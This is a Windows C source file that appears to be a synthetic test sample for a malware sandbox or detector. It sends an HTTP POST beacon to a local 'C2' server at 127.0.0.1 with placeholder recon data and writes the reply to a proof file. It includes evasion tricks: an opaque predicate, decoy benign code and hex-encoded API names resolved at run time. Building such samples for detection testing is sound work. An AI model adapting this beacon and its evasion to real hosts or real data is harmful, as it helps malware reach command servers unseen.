
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <wininet.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "wininet.lib")

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define C2_PATH        "/beacon"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096

static const char *POST_HEADERS =
    "Content-Type: application/x-www-form-urlencoded\r\n";

static const char *POST_BODY =
    "sample_id=g6_02_http_post_wininet&data=RECON_PLACEHOLDER";

typedef BOOL (WINAPI *pfn_CloseHandle_t)(HANDLE);

static void _native_workload_102(void) {
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }
}

int main(void) {
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;

    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;

    _native_workload_102();

    /* NATIVE_DYNAMIC_API_RESOLVED */
    char s_k32[] = {0x6b, 0x65, 0x72, 0x6e, 0x65, 0x6c, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00};
    HMODULE h_k32 = LoadLibraryA(s_k32);
    if (!h_k32) return 1;
    char s_CloseHandle[] = {0x43, 0x6c, 0x6f, 0x73, 0x65, 0x48, 0x61, 0x6e, 0x64, 0x6c, 0x65, 0x00};
    pfn_CloseHandle_t pfn_CloseHandle = (pfn_CloseHandle_t)GetProcAddress(h_k32, s_CloseHandle);
    if (!pfn_CloseHandle) return 1;

    HINTERNET hInternet = NULL;
    HINTERNET hConnect  = NULL;
    HINTERNET hRequest  = NULL;
    char      recvBuf[RECV_BUF_SIZE];
    DWORD     bytesRead = 0;
    int       ret       = EXIT_FAILURE;

    DWORD postLen = (DWORD)strlen(POST_BODY);

    
    hInternet = InternetOpenA(
        "C1Beacon/1.0",
        INTERNET_OPEN_TYPE_DIRECT,
        NULL, NULL, 0);
    if (!hInternet) {
        fprintf(stderr, "[g6_02] InternetOpenA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    
    hConnect = InternetConnectA(
        hInternet,
        C2_HOST,
        (INTERNET_PORT)C2_PORT,
        NULL, NULL,
        INTERNET_SERVICE_HTTP,
        0, 0);
    if (!hConnect) {
        fprintf(stderr, "[g6_02] InternetConnectA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    
    hRequest = HttpOpenRequestA(
        hConnect,
        "POST",
        C2_PATH,
        NULL, NULL, NULL,
        0, 0);
    if (!hRequest) {
        fprintf(stderr, "[g6_02] HttpOpenRequestA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    
    if (!HttpSendRequestA(
            hRequest,
            POST_HEADERS, (DWORD)strlen(POST_HEADERS),
            (LPVOID)POST_BODY, postLen)) {
        fprintf(stderr, "[g6_02] HttpSendRequestA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    
    if (!InternetReadFile(hRequest, recvBuf, sizeof(recvBuf) - 1, &bytesRead)) {
        fprintf(stderr, "[g6_02] InternetReadFile failed: %lu\n", GetLastError());
        goto cleanup;
    }

    if (bytesRead == 0) {
        fprintf(stderr, "[g6_02] Empty response from C2 server — no proof written\n");
        goto cleanup;
    }

    
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_02] CreateFileA proof failed: %lu\n", GetLastError());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRead, &written, NULL);
    pfn_CloseHandle(hProof);

    printf("[g6_02] POST telemetry sent; %lu bytes received; proof written to %s\n",
           bytesRead, PROOF_PATH);
    ret = EXIT_SUCCESS;

cleanup:
    if (hRequest)  InternetCloseHandle(hRequest);
    if (hConnect)  InternetCloseHandle(hConnect);
    if (hInternet) InternetCloseHandle(hInternet);
    return ret;
}
